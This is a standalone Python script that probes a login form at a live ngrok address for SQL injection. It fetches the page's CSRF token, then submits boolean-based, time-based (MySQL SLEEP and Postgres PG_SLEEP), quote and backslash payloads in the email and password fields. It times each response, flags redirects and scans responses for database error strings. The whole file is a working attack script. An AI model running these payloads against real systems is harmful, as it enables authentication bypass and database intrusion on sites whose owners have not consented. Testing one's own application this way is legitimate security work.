import requests
import re
import time

url = "https://unshedding-jamal-unjewelled.ngrok-free.dev/login"

def test_sqli_custom(email, password):
    session = requests.Session()
    try:
        response = session.get(url, timeout=10)
        token_match = re.search(r'name="_token" value="([^"]+)"', response.text)
        if not token_match:
            return None, 0
        token = token_match.group(1)
        
        data = {
            '_token': token,
            'email': email,
            'password': password,
            'remember': 'on'
        }
        
        start_time = time.time()
        response = session.post(url, data=data, allow_redirects=False, timeout=15)
        end_time = time.time()
        return response, end_time - start_time
    except Exception as e:
        print(f"Request failed: {e}")
        return None, 0

payloads = [
    {"email": "admin@example.com", "password": "password123"}, # normal
    {"email": "admin@example.com' OR 1=1 --", "password": "password123"}, # boolean email
    {"email": "admin@example.com", "password": "' OR 1=1 --"}, # boolean password
    {"email": "admin@example.com' AND (SELECT 1 FROM (SELECT(SLEEP(5)))a) --", "password": "password123"}, # time-based MySQL email
    {"email": "admin@example.com' AND 1=(SELECT 1 FROM PG_SLEEP(5)) --", "password": "password123"}, # time-based Postgres email
    {"email": "admin@example.com\" OR \"1\"=\"1", "password": "password123"}, # double quote boolean
    {"email": "admin@example.com\\", "password": "password123"}, # backslash escape
]

for p in payloads:
    print(f"Testing email: {p['email']} | password: {p['password']}")
    resp, duration = test_sqli_custom(p['email'], p['password'])
    if resp is None:
        print("Failed to get CSRF token")
        continue
    print(f"Status: {resp.status_code}")
    print(f"Duration: {duration:.2f}s")
    if resp.status_code == 302:
        print(f"Redirected to: {resp.headers.get('Location')}")
    if resp.status_code == 200:
        # Look for SQL error clues
        lower_text = resp.text.lower()
        if any(err in lower_text for err in ["sql syntax", "mysql", "postgresql", "pdoexception", "query error"]):
            print("!!! POTENTIAL SQL ERROR DETECTED !!!")
    print("-" * 20)
